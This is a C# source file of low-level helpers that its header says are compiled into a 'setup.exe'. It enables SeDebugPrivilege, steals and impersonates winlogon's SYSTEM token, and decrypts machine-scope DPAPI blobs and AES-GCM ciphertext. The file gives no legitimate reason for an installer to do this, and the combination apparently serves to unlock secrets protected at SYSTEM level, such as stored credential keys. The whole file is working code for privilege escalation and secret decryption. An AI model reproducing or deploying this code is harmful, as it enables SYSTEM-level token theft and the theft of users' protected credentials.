// Shared primitives: SYSTEM impersonation, DPAPI, AES-GCM. Compiled into setup.exe.
using System;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Security.Principal;

static class X {
    [StructLayout(LayoutKind.Sequential)] struct DATA { public int cb; public IntPtr pb; }
    [StructLayout(LayoutKind.Sequential, Pack = 4)] struct TP { public uint Count; public long Luid; public uint Attr; }
    [StructLayout(LayoutKind.Sequential)] struct AUTH {
        public uint cbSize, ver; public IntPtr nonce; public uint cbNonce;
        public IntPtr aad; public uint cbAad; public IntPtr tag; public uint cbTag;
        public IntPtr mac; public uint cbMac; public uint cbAAD; public ulong cbData; public uint flags;
    }

    const uint TOKEN_ALL_ACCESS = 0xF01FF, TOKEN_QUERY = 0x8, TOKEN_ADJUST_PRIVILEGES = 0x20, TOKEN_DUPLICATE = 0x2;
    const uint PROCESS_QUERY_INFORMATION = 0x400, PROCESS_QUERY_LIMITED_INFORMATION = 0x1000;
    const uint SE_PRIVILEGE_ENABLED = 0x2;
    const uint CRYPTPROTECT_SYSTEM = 0x4, CRYPTPROTECT_UI_FORBIDDEN = 0x1;

    [DllImport("kernel32.dll")] public static extern IntPtr GetCurrentProcess();
    [DllImport("kernel32.dll", SetLastError = true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
    [DllImport("kernel32.dll", SetLastError = true)] public static extern bool CloseHandle(IntPtr h);
    [DllImport("advapi32.dll", SetLastError = true)] static extern bool OpenProcessToken(IntPtr p, uint a, out IntPtr t);
    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)] static extern bool LookupPrivilegeValue(string h, string n, out long l);
    [DllImport("advapi32.dll", SetLastError = true)] static extern bool AdjustTokenPrivileges(IntPtr t, bool d, ref TP n, int b, IntPtr p, IntPtr r);
    [DllImport("advapi32.dll", SetLastError = true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr s, int imp, int ty, out IntPtr d);
    [DllImport("advapi32.dll", SetLastError = true)] static extern bool ImpersonateLoggedOnUser(IntPtr t);
    [DllImport("advapi32.dll", SetLastError = true)] static extern bool RevertToSelf();
    [DllImport("crypt32.dll", SetLastError = true)] static extern bool CryptUnprotectData(ref DATA i, IntPtr d, IntPtr e, IntPtr r, IntPtr p, uint f, ref DATA o);
    [DllImport("kernel32.dll")] static extern IntPtr LocalFree(IntPtr h);

    [DllImport("bcrypt.dll")] static extern int BCryptOpenAlgorithmProvider(out IntPtr h, string a, string i, uint f);
    [DllImport("bcrypt.dll")] static extern int BCryptSetProperty(IntPtr h, string p, byte[] v, int l, uint f);
    [DllImport("bcrypt.dll")] static extern int BCryptGenerateSymmetricKey(IntPtr h, out IntPtr k, IntPtr o, int ol, byte[] s, int sl, uint f);
    [DllImport("bcrypt.dll")] static extern int BCryptDecrypt(IntPtr k, byte[] i, int il, ref AUTH a, byte[] iv, int ivl, byte[] o, int ol, out int res, uint f);
    [DllImport("bcrypt.dll")] static extern int BCryptDestroyKey(IntPtr k);
    [DllImport("bcrypt.dll")] static extern int BCryptCloseAlgorithmProvider(IntPtr h, uint f);

    public static bool Enable(string priv) {
        IntPtr t;
        if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, out t)) return false;
        try {
            long luid;
            if (!LookupPrivilegeValue(null, priv, out luid)) return false;
            TP tp = new TP(); tp.Count = 1; tp.Luid = luid; tp.Attr = SE_PRIVILEGE_ENABLED;
            return AdjustTokenPrivileges(t, false, ref tp, 0, IntPtr.Zero, IntPtr.Zero);
        } finally { CloseHandle(t); }
    }

    // Duplicate winlogon's SYSTEM token and impersonate. Caller closes the handle.
    public static IntPtr ImpersonateSystem() {
        Enable("SeDebugPrivilege");
        Process[] p = Process.GetProcessesByName("winlogon");
        if (p.Length == 0) return IntPtr.Zero;
        IntPtr h = OpenProcess(PROCESS_QUERY_INFORMATION, false, p[0].Id);
        if (h == IntPtr.Zero) h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, false, p[0].Id);
        if (h == IntPtr.Zero) return IntPtr.Zero;
        IntPtr tok = IntPtr.Zero, dup = IntPtr.Zero;
        try {
            if (!OpenProcessToken(h, TOKEN_DUPLICATE | TOKEN_QUERY, out tok)) return IntPtr.Zero;
            if (!DuplicateTokenEx(tok, TOKEN_ALL_ACCESS, IntPtr.Zero, 2, 2, out dup)) return IntPtr.Zero;
            if (!ImpersonateLoggedOnUser(dup)) return IntPtr.Zero;
            return dup;
        } finally { if (tok != IntPtr.Zero) CloseHandle(tok); CloseHandle(h); }
    }

    public static void Revert() { try { RevertToSelf(); } catch { } }

    public static byte[] Dpapi(byte[] data) {
        if (data == null || data.Length == 0) return null;
        DATA i = new DATA(); i.cb = data.Length; i.pb = Marshal.AllocHGlobal(data.Length);
        Marshal.Copy(data, 0, i.pb, data.Length);
        DATA o = new DATA();
        try {
            if (!CryptUnprotectData(ref i, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero,
                    CRYPTPROTECT_SYSTEM | CRYPTPROTECT_UI_FORBIDDEN, ref o)) return null;
            byte[] r = new byte[o.cb];
            Marshal.Copy(o.pb, r, 0, o.cb);
            return r;
        } finally {
            Marshal.FreeHGlobal(i.pb);
            if (o.pb != IntPtr.Zero) LocalFree(o.pb);
        }
    }

    public static byte[] Gcm(byte[] key, byte[] nonce, byte[] ct, byte[] tag) {
        if (key == null || key.Length != 32 || nonce.Length != 12 || tag.Length != 16) return null;
        IntPtr hA = IntPtr.Zero, hK = IntPtr.Zero;
        IntPtr pN = Marshal.AllocHGlobal(nonce.Length), pT = Marshal.AllocHGlobal(tag.Length);
        try {
            Marshal.Copy(nonce, 0, pN, nonce.Length);
            Marshal.Copy(tag, 0, pT, tag.Length);
            if (BCryptOpenAlgorithmProvider(out hA, "AES", null, 0) != 0) return null;
            byte[] mode = System.Text.Encoding.Unicode.GetBytes("ChainingModeGCM\0");
            if (BCryptSetProperty(hA, "ChainingMode", mode, mode.Length, 0) != 0) return null;
            if (BCryptGenerateSymmetricKey(hA, out hK, IntPtr.Zero, 0, key, key.Length, 0) != 0) return null;
            AUTH a = new AUTH();
            a.cbSize = (uint)Marshal.SizeOf(typeof(AUTH)); a.ver = 1;
            a.nonce = pN; a.cbNonce = (uint)nonce.Length; a.tag = pT; a.cbTag = (uint)tag.Length;
            byte[] buf = new byte[ct.Length];
            int res;
            if (BCryptDecrypt(hK, ct, ct.Length, ref a, null, 0, buf, buf.Length, out res, 0) != 0) return null;
            byte[] r = new byte[res]; Buffer.BlockCopy(buf, 0, r, 0, res); return r;
        } finally {
            if (hK != IntPtr.Zero) BCryptDestroyKey(hK);
            if (hA != IntPtr.Zero) BCryptCloseAlgorithmProvider(hA, 0);
            Marshal.FreeHGlobal(pN); Marshal.FreeHGlobal(pT);
        }
    }
}
